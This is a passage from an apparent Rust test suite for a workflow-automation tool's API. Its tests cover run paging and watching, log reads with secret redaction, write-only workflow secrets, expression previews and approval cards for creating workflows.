    read.await;
    settle().await;
    status.replace("failed");
    assert!(!pending.is_settled());
    rt::time::advance(10_000).await;
    let result = capped("run_workflow", &pending.await);
    assert_eq!(result["finished"], true);
    assert_eq!(result["run"]["status"], "failed");
    status.replace("running");
    let controller = AbortController::new();
    let workflow = s.definition();
    let read = first_read(&s, move || run_record(&workflow, "running"));
    let aborted = start(&s, "run_workflow", wf1(json!({ "wait": true })), controller.signal());
    read.await;
    settle().await;
    controller.abort();
    let answer = aborted.await;
    assert!(!is_error(&answer));
    assert_eq!(body(&answer)["finished"], false);
    assert_eq!(s.api.listener_count(), 0);
}

/// get_workflow_runs {runId} fits outputs and {runId, nodeId} pages whole Unicode output without losing bytes
#[rt::test]
async fn runs_fit_and_page_outputs() {
    let s = sandbox();
    let huge = json!({ "text": "😀語é\"\n".repeat(15_000) });
    let blocks = json!({
        "a": { "nodeId": "a", "name": "Work", "type": "code", "status": "succeeded", "attempt": 1, "output": huge },
        "b": { "nodeId": "b", "name": "Finish", "type": "code", "status": "succeeded", "attempt": 1, "output": { "done": true }, "outputTruncated": true },
    });
    s.serve_run(with(run_record(&s.definition(), "succeeded"), json!({ "blocks": blocks })));
    s.api
        .serve("GET", "/api/workflow-runs/run-1/nodes/a/output", 200, json!({ "output": huge }))
        .serve("GET", "/api/workflow-runs/run-1/nodes/b/output", 200, json!({ "output": { "done": true } }));
    let result = s.call("get_workflow_runs", run_id()).await;
    let blocks = &result["blocks"];
    assert_eq!(blocks[0].get("output"), None);
    assert_eq!(blocks[0]["outputTruncated"], true);
    assert!(blocks[0]["outputText"].as_str().unwrap().starts_with("{\"text\":\"😀語é"));
    assert_eq!(blocks[1]["output"], json!({ "done": true }));
    assert_eq!(blocks[1]["outputTruncated"], true);
    assert_matches_re!(text_of(&result, "outputNote"), r"get_workflow_runs \{runId, nodeId\}");
    let removed = with(run_id(), json!({ "includeOutputs": false }));
    assert_matches_re!(s.refuses("get_workflow_runs", removed, "INVALID_ARGUMENT").await, r"includeOutputs");
    let of_node = |over: Value| with(run_id(), over);
    let mut text = String::new();
    let mut offset = json!(0);
    for _ in 0..10 {
        let window = s.call("get_workflow_runs", of_node(json!({ "nodeId": "Work", "outputOffset": offset }))).await;
        text.push_str(window["outputText"].as_str().unwrap());
        let Some(next) = window.get("nextOffset") else { break };
        offset = next.clone();
    }
    assert_eq!(json::parse(&text).unwrap(), huge);
    assert_eq!(s.call("get_workflow_runs", of_node(json!({ "nodeId": "Finish" }))).await["output"], json!({ "done": true }));
    assert_matches_re!(s.refuses("get_workflow_runs", of_node(json!({ "nodeId": "Ghost" })), "NODE_NOT_FOUND").await, r"Work");
    assert_matches_re!(s.refuses("get_workflow_runs", of_node(json!({ "nodeId": "constructor" })), "NODE_NOT_FOUND").await, r"Work");
    s.api.serve("GET", "/api/workflow-runs/run-9", 404, failure("RUN_NOT_FOUND", "Missing"));
    let missing = s.refuses("get_workflow_runs", json!({ "runId": "run-9" }), "RUN_NOT_FOUND").await;
    assert_matches_re!(missing, r"get_workflow_runs \{workflowId\}");
}

/// get_workflow_runs {runId}: a block's report shows its outcome and summary, never its outputs again (they are in its fitted output)
#[rt::test]
async fn a_report_never_repeats_its_outputs() {
    let s = sandbox();
    let big = json!({ "notes": "x".repeat(900 * 1024) });
    let report = json!({ "outcome": "approved", "summary": "ok", "outputs": big, "sessionId": "s", "reportedAt": STAMP });
    let output = json!({ "text": "done", "summary": "ok", "outputs": big });
    let blocks = json!({
        "a": { "nodeId": "a", "name": "Work", "type": "agent", "status": "succeeded", "attempt": 1, "output": output, "report": report },
        "b": { "nodeId": "b", "name": "Finish", "type": "code", "status": "succeeded", "attempt": 1, "output": { "done": true } },
    });
    s.serve_run(with(run_record(&s.definition(), "succeeded"), json!({ "blocks": blocks })));
    let result = ok(&s.exec("get_workflow_runs", run_id()).await);
    assert!(bytes(&result) as i64 <= MAX_RESULT_BYTES, "the result stays within its budget");
    assert_eq!(result["blocks"][0]["report"], json!({ "outcome": "approved", "summary": "ok", "reportedAt": STAMP }));
    assert_eq!(result["blocks"][0]["outputTruncated"], true, "the outputs ride the fitted output");
}

/// get_workflow_runs {workflowId} pages a workflow's runs; runId-only fields need a runId
#[rt::test]
async fn runs_of_a_workflow_are_paged() {
    let s = sandbox();
    let answer = json!({ "runs": [run_record(&s.definition(), "succeeded")], "before": "cursor-2" });
    s.api.serve("GET", "/api/workflows/wf-1/runs", 200, answer);
    let page = s.call("get_workflow_runs", json!({ "workflowId": "wf-1", "limit": 5, "before": "cursor-1" })).await;
    assert_eq!(s.last()["query"], json!({ "limit": "5", "before": "cursor-1" }));
    assert_eq!((pluck(&page["runs"], "runId"), pluck(&page["runs"], "status")), (vec![json!("run-1")], vec![json!("succeeded")]));
    assert_eq!(page["before"], "cursor-2");
    let bad = "INVALID_ARGUMENT";
    assert_matches_re!(s.refuses("get_workflow_runs", json!({}), bad).await, r"workflowId .* or runId");
    let of_workflow = json!({ "workflowId": "wf-1", "nodeId": "Work", "waitSeconds": 5 });
    assert_matches_re!(s.refuses("get_workflow_runs", of_workflow, bad).await, r"nodeId, waitSeconds need runId");
    assert_matches_re!(s.refuses("get_workflow_runs", with(run_id(), json!({ "log": "stdout" })), bad).await, r"log needs nodeId");
    s.refuses("get_workflow_runs", with(run_id(), json!({ "waitSeconds": 601 })), bad).await;
}

/// get_workflow_runs {workflowId} leaves out the last runs of a list too big for one result, and says how many
#[rt::test]
async fn a_run_list_past_the_cap_says_how_many_it_left_out() {
    let s = sandbox();
    let runs: Vec<Value> = (0..50)
        .map(|n| with(run_record(&s.definition(), "failed"), json!({ "id": format!("run-{n}"), "error": "語".repeat(500) })))
        .collect();
    s.api.serve("GET", "/api/workflows/wf-1/runs", 200, json!({ "runs": runs, "before": null }));
    let page = ok(&s.exec("get_workflow_runs", json!({ "workflowId": "wf-1", "limit": 50 })).await);
    assert!(bytes(&page) as i64 <= MAX_RESULT_BYTES, "the result stays within its budget");
    assert_eq!(page["truncated"], true);
    let kept = page["runs"].as_array().unwrap().len();
    assert!(kept > 0);
    assert_eq!(page["omitted"], 50 - kept);
    assert_eq!(page["runs"][kept - 1]["runId"], format!("run-{}", kept - 1), "the newest are kept");
    assert_matches_re!(text_of(&page, "note"), "smaller limit");
}

/// get_workflow_runs {runId, waitSeconds} waits on the bus for an active run to end (watch), and returns at once for an ended one
#[rt::test(paused)]
async fn runs_watch_until_the_run_ends() {
    let s = sandbox();
    let status = Rc::new(RefCell::new("running"));
    let (read_status, workflow) = (status.clone(), s.definition());
    let read = first_read(&s, move || run_record(&workflow, *read_status.borrow()));
    let started = rt::time::monotonic_ms();
    let watch = with(run_id(), json!({ "waitSeconds": 120 }));
    let pending = start(&s, "get_workflow_runs", watch.clone(), AbortSignal::never());
    read.await;
    settle().await;
    status.replace("succeeded");
    finished_event(&s);
    let result = capped("get_workflow_runs", &pending.await);
    assert!(rt::time::monotonic_ms() - started < 10_000.0, "on its event, not at the next re-read");
    assert_eq!(result["finished"], true);
    assert_eq!(result["run"]["status"], "succeeded");
    assert_eq!(s.api.listener_count(), 0);
    let again = s.call("get_workflow_runs", watch).await;
    assert_eq!(again["finished"], true);
    assert_eq!(s.api.listener_count(), 0);
}

/// get_workflow_runs {runId, nodeId, log} reads a block's stdout/stderr: tail defaults and paging
#[rt::test]
async fn runs_read_a_blocks_log() {
    let s = sandbox();
    let block = json!({
        "nodeId": "a", "name": "Work", "type": "shell", "status": "failed", "attempt": 1,
        "error": { "kind": "exit_code", "message": "exit 1" }, "logs": { "stdoutBytes": 100_000, "stderrBytes": 12 },
    });
    s.serve_run(with(run_record(&s.definition(), "failed"), json!({ "blocks": { "a": block } })));
    let number = |text: Option<String>| text.unwrap().parse::<usize>().unwrap();
    s.api.serve_fn("GET", "/api/workflow-runs/run-1/nodes/a/log", move |call| {
        if query(call, "stream").as_deref() == Some("stderr") {
            return reply(200, json!({ "text": "boom «secret:JIRA_AUTH»", "nextOffset": 12 }));
        }
        let (offset, max_bytes) = (number(query(call, "offset")), number(query(call, "maxBytes")));
        reply(200, json!({ "text": "o".repeat(max_bytes), "nextOffset": offset + max_bytes }))
    });
    let log = |stream: &str, over: Value| with(with(run_id(), json!({ "nodeId": "Work", "log": stream })), over);
    let tail = s.call("get_workflow_runs", log("stdout", json!({}))).await;
    let asked = s.last()["query"].clone();
    let asked = |key: &str| number(asked[key].as_str().map(str::to_owned));
    assert_eq!(s.last()["query"]["stream"], "stdout");
    assert_eq!(asked("offset") + asked("maxBytes"), 100_000, "the default window ends at the log's end");
    assert_eq!(tail["offset"], asked("offset"));
    assert_eq!(tail["logBytes"], 100_000);
    assert_eq!(tail.get("nextOffset"), None);
    let head = s.call("get_workflow_runs", log("stdout", json!({ "outputOffset": 0 }))).await;
    assert_eq!(head["offset"], 0);
    assert_eq!(head["nextOffset"], head["text"].as_str().unwrap().len(), "an unredacted window's next offset is exact");
    let err = s.call("get_workflow_runs", log("stderr", json!({}))).await;
    assert_eq!(err["text"], "boom «secret:JIRA_AUTH»");
    assert_eq!(err.get("nextOffset"), None);
    assert_eq!(err["block"]["error"]["kind"], "exit_code");
}

/// Block `a`'s stderr as the daemon serves it, its value `hunter2` masked.
struct ServedLog {
    sandbox: Rc<Sandbox>,
    path: String,
    size: Rc<Cell<usize>>,
    /// The windows asked for, in bytes.
    windows: Rc<RefCell<Vec<usize>>>,
}

fn served_log() -> ServedLog {
    let s = sandbox();
    let path = s.root.join("stderr.log");
    let (size, windows) = (Rc::new(Cell::new(0)), Rc::new(RefCell::new(vec![])));
    let (run, logged) = (run_record(&s.definition(), "failed"), size.clone());
    s.api.serve_fn("GET", RUN, move |_| {
        let logs = json!({ "stdoutBytes": 0, "stderrBytes": logged.get() });
        let block = json!({ "nodeId": "a", "name": "Work", "type": "shell", "status": "failed", "attempt": 1, "logs": logs });
        reply(200, json!({ "run": with(run.clone(), json!({ "blocks": { "a": block } })) }))
    });
    let redactor = create_redactor(&[("JIRA_AUTH".to_owned(), "hunter2".to_owned())].into());
    let (weak, file, asked) = (Rc::downgrade(&s.api), path.clone(), windows.clone());
    s.api.overrides.borrow_mut().request = Some(Rc::new(move |method, path, opts| {
        let (api, file, redactor, asked) = (weak.upgrade().unwrap(), file.clone(), redactor.clone(), asked.clone());
        Box::pin(async move {
            if path != "/api/workflow-runs/run-1/nodes/a/log" {
                return api.default_request(method, &path, opts).await;
            }
            let query = opts.query.unwrap();
            let number = |key: &str| query[key].parse::<i64>().unwrap();
            let max_bytes = number("maxBytes");
            asked.borrow_mut().push(max_bytes as usize);
            let window = read_log_window(&file, number("offset"), Some(max_bytes), Some(&redactor), ReadLogWindowOptions::default()).await?;
            Ok(reply(200, json!({ "text": window.text, "nextOffset": window.next_offset, "eof": window.eof, "size": window.size })))
        })
    }));
    ServedLog { sandbox: s, path, size, windows }
}

impl ServedLog {
    fn write(&self, log: &str) {
        std::fs::write(&self.path, log).unwrap();
        self.size.set(log.len());
    }
    async fn read(&self, over: Value) -> Value {
        self.sandbox.call("get_workflow_runs", with(with(run_id(), json!({ "nodeId": "Work", "log": "stderr" })), over)).await
    }
    /// The whole text, paged from offset 0.
    async fn pages(&self) -> String {
        let (mut pages, mut offset) = (String::new(), json!(0));
        while !offset.is_null() {
            let page = self.read(json!({ "outputOffset": offset })).await;
            pages.push_str(page["text"].as_str().unwrap());
            offset = page.get("nextOffset").cloned().unwrap_or_default();
        }
        pages
    }
}

fn masked(log: &str) -> String {
    log.replace("hunter2", "«secret:JIRA_AUTH»")
}

/// get_workflow_runs {runId, nodeId, log}: a masked log whose escapes outgrow the window keeps its end, and pages without a gap
#[rt::test]
async fn a_masked_log_keeps_its_end_and_pages_without_a_gap() {
    let s = served_log();
    let raw: String = (0..5_000).map(|i| if i % 500 == 250 { format!("row {i} hunter2\n") } else { format!("row {i} working\n") }).collect();
    s.write(&raw);
    let tail = s.read(json!({})).await;
    assert!(tail["text"].as_str().unwrap().ends_with("row 4999 working\n"), "the tail ends where the log ends");
    assert_eq!(tail.get("nextOffset"), None);
    assert_eq!(s.pages().await, masked(&raw));
}

/// get_workflow_runs {runId, nodeId, log}: a page that ends inside a character, a secret or its placeholder loses and repeats nothing
#[rt::test]
async fn a_log_page_loses_and_repeats_nothing_at_its_end() {
    let s = served_log();
    s.write("-");
    s.read(json!({})).await;
    let window = s.windows.borrow()[0];
    let log = |head: &str, lead: usize| format!("{head}{}hunter2語{}", "a".repeat(lead - head.len()), "b".repeat(2 * window - lead));
    let sweep = async |head: &str, end: usize| {
        for lead in end - 40..=end {
            let raw = log(head, lead);
            s.write(&raw);
            assert!(s.pages().await == masked(&raw), "a secret {} bytes before the window's end", end - lead);
        }
    };
    sweep("", window).await;
    // A secret at the start makes the first page a narrower window, served whole.
    s.write(&log("hunter2", window / 2));
    s.read(json!({ "outputOffset": 0 })).await;
    let narrower = *s.windows.borrow().last().unwrap();
    sweep("hunter2", narrower).await;
}

/// delete_workflow needs confirm: true
#[rt::test]
async fn delete_needs_confirm() {
    let s = sandbox();
    s.api.serve("DELETE", WF, 200, json!({ "ok": true }));
    s.refuses("delete_workflow", json!({ "workflowId": "wf-1" }), "INVALID_ARGUMENT").await;
    s.refuses("delete_workflow", json!({ "workflowId": "wf-1", "confirm": false }), "INVALID_ARGUMENT").await;
    let deleted = s.call("delete_workflow", json!({ "workflowId": "wf-1", "confirm": true })).await;
    assert_eq!(deleted, json!({ "deleted": true, "workflowId": "wf-1" }));
}

/// secrets are write-only and scoped; external callers set with value or delete; malformed or oversized secret inputs are refused
#[rt::test]
async fn secrets_are_write_only_and_scoped() {
    let s = sandbox();
    s.api
        .serve("PUT", "/api/workflow-secrets/*", 200, json!({ "ok": true }))
        .serve("DELETE", "/api/workflow-secrets/*", 204, Value::Null);
    let set = s.call("set_workflow_secret", json!({ "name": "TOKEN", "value": "must-stay-private" })).await;
    assert_eq!(set, json!({ "set": true, "name": "TOKEN", "scope": "global" }));
    let short = s.call("set_workflow_secret", json!({ "name": "PIN", "value": "12", "workflowId": "wf-1" })).await;
    assert!(json::truthy(&short["warning"]));
    assert_eq!(s.last()["query"], json!({ "workflowId": "wf-1" }));
    let deleted = s.call("set_workflow_secret", json!({ "name": "OLD", "delete": true, "workflowId": "wf-1" })).await;
    assert_eq!(deleted, json!({ "deleted": true, "name": "OLD", "scope": "workflow", "workflowId": "wf-1" }));
    assert_eq!(s.last(), json!({ "method": "DELETE", "path": "/api/workflow-secrets/OLD", "query": { "workflowId": "wf-1" } }));
    let row = json!({ "name": "TOKEN", "scope": "global", "updatedAt": STAMP });
    let leaky = with(row.clone(), json!({ "value": "must-stay-private" }));
    s.api.serve("GET", "/api/workflow-secrets", 200, json!({ "secrets": [leaky] }));
    let listed = s.call("list_workflow_secrets", json!({ "workflowId": "wf-1" })).await;
    assert_eq!(listed["secrets"], json!([row]));
    assert_eq!(s.last()["query"], json!({ "workflowId": "wf-1" }));
    let bad = "INVALID_ARGUMENT";
    s.refuses("set_workflow_secret", json!({ "name": "lower", "value": "x" }), bad).await;
    s.refuses("set_workflow_secret", json!({ "name": "BIG", "value": "x".repeat(64 * 1024 + 1) }), bad).await;
    assert_matches_re!(s.refuses("set_workflow_secret", json!({ "name": "NONE" }), bad).await, r"value is required");
    assert_matches_re!(s.refuses("set_workflow_secret", json!({ "name": "BOTH", "value": "v", "delete": true }), bad).await, r"not both");
}

/// get_workflow maps workflow errors, bounds problem detail and hides internal failures
#[rt::test]
async fn get_maps_errors_and_hides_internals() {
    let s = sandbox();
    let fail = async |status: i64, answer: Value| {
        s.api.serve("GET", "/api/workflows/nope", status, answer);
        s.exec("get_workflow", json!({ "workflowId": "nope" })).await
    };
    refused(&fail(409, failure("REVISION_CONFLICT", "stale")).await, "REVISION_CONFLICT");
    let problems: Vec<_> = (0..150)
        .map(|i| json!({ "severity": if i == 149 { "error" } else { "warning" }, "code": format!("c{i}"), "message": format!("m{i}") }))
        .collect();
    let many = fail(400, json!({ "error": { "code": "INVALID_WORKFLOW", "message": "bad", "problems": problems } })).await;
    refused(&many, "INVALID_WORKFLOW");
    let detail = &body(&many)["detail"];
    assert_eq!(detail["problems"].as_array().unwrap().len(), 100);
    assert_eq!(detail["problems"][0]["code"], "c149");
    assert_eq!(detail["problemsOmitted"], 50);
    assert_eq!(detail["errorCount"], 1);
    for (status, code) in [(503, "HOST_UNAVAILABLE"), (500, "INTERNAL")] {
        let error = fail(status, json!({ "message": "/secret/path failed" })).await;
        refused(&error, code);
        assert!(!json::stringify(&error).contains("/secret/path"));
    }
}

/// wide definitions retain every block identity in an outline and allow full per-block reads
#[rt::test]
async fn wide_definitions_are_outlined() {
    let s = sandbox();
    let source = |i: usize| format!("{}\nreturn {i};", "padding ".repeat(100));
    let nodes: Vec<_> = (0..200).map(|i| node(&format!("n{i}"), &format!("Block{i}"), "code", json!({ "source": source(i) }))).collect();
    s.serve_definition(&s.definition_with(json!({ "nodes": nodes, "edges": [] })));
    for result in [s.call("create_workflow", draft()).await, s.call("get_workflow", json!({ "workflowId": "wf-1" })).await] {
        assert_eq!(result["blocksOutlined"], true);
        let nodes = &result["workflow"]["nodes"];
        assert_eq!(pluck(nodes, "id"), (0..200).map(|i| format!("n{i}")).collect::<Vec<_>>());
        assert_eq!(nodes[0]["type"], "code");
        assert_eq!(nodes[0].get("config"), None);
    }
    let one = s.call("get_workflow", json!({ "workflowId": "wf-1", "node": "Block7" })).await;
    assert_eq!(one["node"]["config"]["source"], source(7));
}

/// preview_expression sends one request per call and names the templates it rendered
#[rt::test]
async fn preview_expression_names_its_templates() {
    let s = sandbox();
    let available = json!({
        "nodes": { "Work": { "status": "succeeded", "output": { "type": "object", "keys": { "score": "number" } } } },
        "run": {}, "project": {}, "workflow": { "id": "wf-1", "name": "Demo" }, "secrets": ["TOKEN"],
    });
    let answer = json!({
        "results": [
            { "text": "3", "bytes": 1, "warnings": [], "errors": [] },
            { "missing": true, "bytes": 0, "warnings": ["{{ input.x }} is empty: nothing at input.x"], "errors": [] },
        ],
        "node": { "id": "b", "name": "Finish", "type": "code" },
        "source": { "run": "reached-node", "runId": "run-1", "runStatus": "succeeded", "runTest": false, "runQueuedAt": STAMP, "pinned": [] },
        "available": available,
        "notes": [],
    });
    s.api.serve("POST", PREVIEW_WF, 200, answer);
    let templates = json!(["{{ nodes.Work.output.score }}", "{{ input.x }}"]);
    let preview = |over: Value| with(json!({ "workflowId": "wf-1" }), over);
    let args = preview(json!({ "node": "Finish", "templates": templates, "mode": "value", "usePinned": true, "runId": "run-1" }));
    let result = s.call("preview_expression", args).await;
    let sent = json!({ "templates": templates, "mode": "value", "usePinned": true, "node": "Finish", "runId": "run-1" });
    assert_eq!(s.last(), json!({ "method": "POST", "path": PREVIEW_WF, "body": sent }));
    assert_eq!(result["node"], "Finish");
    assert_eq!(Value::Array(pluck(&result["results"], "template")), templates);
    assert_eq!(result["results"][1]["missing"], true);
    assert_eq!(result["available"], available);

    s.call("preview_expression", preview(json!({ "template": "{{ trigger }}" }))).await;
    assert_eq!(s.last()["body"], json!({ "templates": ["{{ trigger }}"], "mode": "text", "usePinned": false }));
    let bad = "INVALID_ARGUMENT";
    assert_matches_re!(s.refuses("preview_expression", preview(json!({})), bad).await, r"template");
    s.refuses("preview_expression", preview(json!({ "template": "a", "templates": ["b"] })), bad).await;
    s.refuses("preview_expression", preview(json!({ "templates": vec!["x"; 21] })), bad).await;
    s.api.serve("POST", PREVIEW_WF, 404, failure("NODE_NOT_FOUND", "No block Nobody."));
    let unknown = preview(json!({ "template": "x", "node": "Nobody" }));
    assert_matches_re!(s.refuses("preview_expression", unknown, "NODE_NOT_FOUND").await, r"get_workflow lists");
    s.api.serve("POST", PREVIEW_WF, 404, failure("RUN_NOT_FOUND", "No run."));
    let gone = preview(json!({ "template": "x", "runId": "gone" }));
    assert_matches_re!(s.refuses("preview_expression", gone, "RUN_NOT_FOUND").await, r"get_workflow_runs");
}

/// preview_expression fits large renders, values and outlines under the result cap
#[rt::test]
async fn preview_expression_fits_large_answers() {
    let s = sandbox();
    let big = "x".repeat(200 * 1024);
    let wide: Map<String, Value> = (0..5000).map(|i| (format!("k{i}"), i.into())).collect();
    let wide = Value::Object(wide);
    let keys: Map<String, Value> = (0..40).map(|i| (format!("key{i}"), "string".into())).collect();
    let nodes: Map<String, Value> =
        (0..200).map(|i| (format!("Block{i}"), json!({ "status": "succeeded", "output": { "type": "object", "keys": keys } }))).collect();
    let answer = json!({
        "results": [
            { "text": big, "bytes": big.len(), "warnings": [], "errors": [] },
            { "value": wide, "valueType": "object", "bytes": bytes(&wide), "warnings": [], "errors": [] },
            { "text": "short", "bytes": 5, "warnings": [], "errors": [] },
        ],
        "node": null,
        "source": { "run": "latest", "runId": "run-1", "pinned": [] },
        "available": { "nodes": nodes, "run": {}, "project": {}, "workflow": { "id": "wf-1", "name": "Demo" }, "secrets": [] },
        "notes": [],
    });
    s.api.serve("POST", PREVIEW_WF, 200, answer);
    let result = s.call("preview_expression", json!({ "workflowId": "wf-1", "templates": ["{{ a }}", "{{ b }}", "{{ c }}"] })).await;
    let [text, value, short] = &result["results"].as_array().unwrap()[..] else { panic!("not three results") };
    assert_matches_re!(text_of(text, "text"), r"\[truncated\]$");
    assert_eq!(value.get("value"), None);
    assert_eq!(value["truncated"], true);
    assert!(value["valueJson"].as_str().unwrap().starts_with("{\"k0\":0"));
    assert_eq!(short["text"], "short");
    assert_eq!(result["available"]["keysOmitted"], true);
    assert_eq!(result["available"]["nodes"]["Block0"], json!({ "status": "succeeded", "output": { "type": "object" } }));
    assert!(result["truncatedFields"].is_array());
}

// ---------------------------------------------------------------------------
// The project union
// ---------------------------------------------------------------------------

/// workflowUnion: the project, every projectOverride, a temp project's workspace and each sub-workflow's own (recursively); removed members are listed, not refused
#[rt::test]
async fn the_union_covers_every_project() {
    let s = sandbox();
    let overridden = |id: &str, name: &str, source: &str, project: &str| {
        with(node(id, name, "code", json!({ "source": source })), json!({ "projectOverride": project }))
    };
    let removed = s.root.join("acme/removed");
    let child = s.definition_with(json!({
        "id": "wf-child", "name": "Child", "project": { "kind": "temp", "workspace": "beta", "source": { "kind": "empty" } },
        "nodes": [overridden("x", "There", "1", &s.other), sub_block("y", "Again", "wf-1")],
    }));
    s.api
        .serve("GET", "/api/workflows/wf-child", 200, definition_answer(&child))
        .serve("GET", "/api/workflows/wf-ghost", 404, failure("WORKFLOW_NOT_FOUND", "gone"));
    let parent = s.definition_and(json!([
        overridden("o", "Web", "2", &s.same),
        overridden("g", "Gone", "3", &removed),
        sub_block("s", "Sub", "wf-child"),
        sub_block("z", "Nowhere", "wf-ghost"),
    ]));
    let parent: Workflow = json::from_value(parent).unwrap();
    let union = workflow_union(&*s.api, [&parent]).await.unwrap();
    assert_eq!(union.projects, [s.own.clone(), s.same.clone(), s.other.clone()]);
    assert_eq!(union.pending_workspaces, ["beta"]);
    assert_eq!(union.missing, [removed]);
    let children: Vec<_> = union.children.iter().map(|child| (child.workflow_id.as_str(), child.name.as_deref())).collect();
    assert_eq!(children, [("wf-child", Some("Child")), ("wf-ghost", None)]);
    assert!(!s.asked("GET", WF), "the parent itself is never re-read (a cycle stops)");
}

/// a chat create's scope is the union: another project makes the Admin card ungrantable even in Full access, and the card names each workspace's git identity
#[rt::test]
async fn a_creates_scope_is_the_union() {
    let s = sandbox();
    s.serve_demo();
    let port = FakeApprovalPort::new();
    let own = s.call_chat("create_workflow", with(draft(), json!({ "reason": "nightly checks" })), &port).await;
    assert_eq!(own["created"], true);
    assert_eq!(card_at(&port, 0)["grantOptions"], json!(["chat"]), "own project only: the workflows chat grant is offered");
    assert_eq!(card_at(&port, 0)["reason"], "nightly checks");
    let elsewhere = json!([{ "type": "code", "name": "Elsewhere", "projectOverride": "beta/app", "config": { "source": "1" } }]);
    let nodes = concat(draft()["nodes"].clone(), elsewhere);
    s.call_chat("create_workflow", with(draft(), json!({ "nodes": nodes })), &port).await;
    let card = card_at(&port, 1);
    assert_eq!(card["grantOptions"], json!([]), "a union beyond the caller's project is never grantable");
    let projects = &card["scope"]["projects"];
    assert_eq!(pluck(projects, "path"), [s.own.as_str(), &s.other]);
    assert_eq!(pluck(projects, "gitAccountLabel"), ["acme-bot", "beta-bot"]);
    let temp = json!({ "kind": "temp", "workspace": "beta", "source": { "kind": "empty" } });
    s.call_chat("create_workflow", with(draft(), json!({ "project": temp })), &port).await;
    let card = card_at(&port, 2);
    assert_eq!(card["grantOptions"], json!([]));
    assert_eq!(card["pendingProjects"], json!([{ "workspace": "beta" }]));
    assert_matches_re!(section_text(&card), r"temporary project in workspace beta.*git: beta-bot");
}

// ---------------------------------------------------------------------------
// Previews and PREVIEW_TOO_LARGE
// ---------------------------------------------------------------------------

/// a create card is complete: triggers, code and shell in full, the whole HTTP request, agent prompts in full incl. a saved prompt's body by title, the union, validation problems
#[rt::test]
async fn a_create_card_is_complete() {
    let s = sandbox();
    s.serve_demo();
    let prompt = "Review {project}.\n".repeat(400);
    s.api.serve("GET", "/api/saved-prompts/p1", 200, json!({ "id": "p1", "title": "Review checklist", "body": prompt, "projectPath": s.own }));
    let problem = json!({ "severity": "warning", "code": "unreachable", "message": "Notes is unreachable" });
    s.api.serve("POST", "/api/workflows/validate", 200, json!({ "problems": [problem] }));
    let source = format!("export default async function () {{\n{}}}", "  step();\n".repeat(3_000));
    s.api.serve("GET", "/api/session-profiles", 200, json!({ "profiles": [{ "id": "prof-x", "name": "Reviewer" }], "errors": [] }));
    let port = FakeApprovalPort::answering(denied(Some("not now")));
    let accounts = json!({ "strategy": "fixed", "accounts": ["acct-1"] });
    let nodes = json!([
        { "type": "trigger.schedule", "name": "Nightly", "config": { "preset": { "kind": "daily", "time": "03:00" }, "cron": "0 3 * * *" } },
        { "type": "code", "name": "Prepare", "config": { "source": source } },
        {
            "type": "shell", "name": "Build",
            "config": { "script": "make all\n./deploy.sh", "env": [{ "name": "TOKEN", "value": "{{ secrets.DEPLOY_TOKEN }}" }] }
        },
        {
            "type": "http", "name": "Notify",
            "config": {
                "method": "POST", "url": "https://hooks.example.com/x", "headers": [{ "name": "Authorization", "value": "Bearer {{ secrets.HOOK }}" }],
                "body": { "kind": "json", "value": "{\"ok\":true}" }
            }
        },
        {
            "type": "agent", "name": "Fix",
            "config": {
                "prompt": { "kind": "text", "text": "Fix every failing test.\nThen commit." },
                "chain": [{ "agent": "claude", "model": "opus", "accounts": accounts }]
            }
        },
        {
            "type": "agent", "name": "Gone",
            "config": { "prompt": { "kind": "text", "text": "Go." }, "chain": [{ "agent": "codex", "model": "gpt-5" }], "profileId": "prof-gone" }
        },
        {
            "type": "agent", "name": "Review",
            "config": {
                "prompt": { "kind": "saved", "promptId": "p1", "append": "Be brief." }, "chain": [{ "agent": "codex", "model": "gpt-5" }],
                "profileId": "prof-x", "autonomyNote": false,
                "outcomes": [{ "id": "approved", "label": "Approved" }, { "id": "rejected", "description": "It needs work" }],
                "outputs": [
                    { "name": "severity", "type": "enum", "values": ["low", "high"], "required": false },
                    { "name": "count", "type": "number", "description": "Findings" }
                ],
                "whenOnlyWatchLoopsRemain": "wait", "whenAllBurnt": { "kind": "wait-for-reset", "maxWaitHours": 5 }
            }
        },
        {
            "type": "agent", "name": "Again",
            "config": {
                "prompt": { "kind": "text", "text": "Go on." }, "chain": [{ "agent": "codex", "model": "gpt-5" }],
                "session": { "kind": "continue", "fromNode": "Review" }, "profileId": "prof-x"
            }
        },
    ]);
    let args = json!({
        "name": "Nightly", "project": { "kind": "existing", "project": "acme/api" }, "nodes": nodes,
        "edges": [{ "source": "Nightly", "target": "Prepare" }, { "source": "Prepare", "target": "Build" }],
    });
    let result = s.exec_chat("create_workflow", args, &port).await;
    assert_matches_re!(refused(&result, "APPROVAL_DENIED"), r"not now");
    assert!(!s.asked("POST", "/api/workflows"), "denied: nothing created");
    let card = card_at(&port, 0);
    assert_eq!(card["kind"], "admin");
    assert_eq!(card["family"], "workflows");
    assert_matches_re!(text_of(&card, "title"), r"Nightly");
    let triggers = find_section(&card, "", |title| title == "Triggers").unwrap();
    assert_matches_re!(text_of(triggers, "text"), r"Nightly: ");
    assert_eq!(titled(&card, "Code · Prepare")["text"], source, "code in full");
    assert_eq!(titled(&card, "Shell (bash) · Build")["text"], "make all\n./deploy.sh");
    let environment = json!([{ "label": "env TOKEN", "value": "{{ secrets.DEPLOY_TOKEN }}" }]);
    assert_eq!(titled(&card, "Shell environment · Build")["rows"], environment);
    let http = titled(&card, "HTTP · Notify")["rows"].as_array().unwrap();
    let request = [
        json!({ "label": "Request", "value": "POST https://hooks.example.com/x" }),
        json!({ "label": "Header Authorization", "value": "Bearer {{ secrets.HOOK }}" }),
    ];
    assert_eq!(http[..2], request);
    assert_eq!(titled(&card, "HTTP body (json) · Notify")["text"], "{\"ok\":true}");
    assert_eq!(titled(&card, "Prompt · Fix")["text"], "Fix every failing test.\nThen commit.");
    let agent = json::stringify(titled(&card, "Agent · Fix"));
    assert_matches_re!(agent, r"claude · opus · fixed, accounts acct-1");
    assert_matches_re!(agent, r#""Permission mode","value":"Full access, unattended","state":"flagged""#);
    let profile = |title: &str| {
        let rows = titled(&card, title)["rows"].as_array().unwrap();
        rows.iter().find(|row| row["label"] == "Agent Profile").map(|row| row["value"].clone())
    };
    assert_eq!(profile("Agent · Fix"), Some(json!("Global")));
    assert_eq!(profile("Agent · Gone"), Some(json!("prof-gone")), "a profile that is gone keeps its id");
    let settings = [
        json!({ "label": "Agent Profile", "value": "Reviewer" }),
        json!({ "label": "Runs up to", "value": "240 min" }),
        json!({ "label": "Outcomes", "value": "approved (Approved); rejected: It needs work" }),
        json!({ "label": "Outputs", "value": "severity (low | high, optional); count (number): Findings" }),
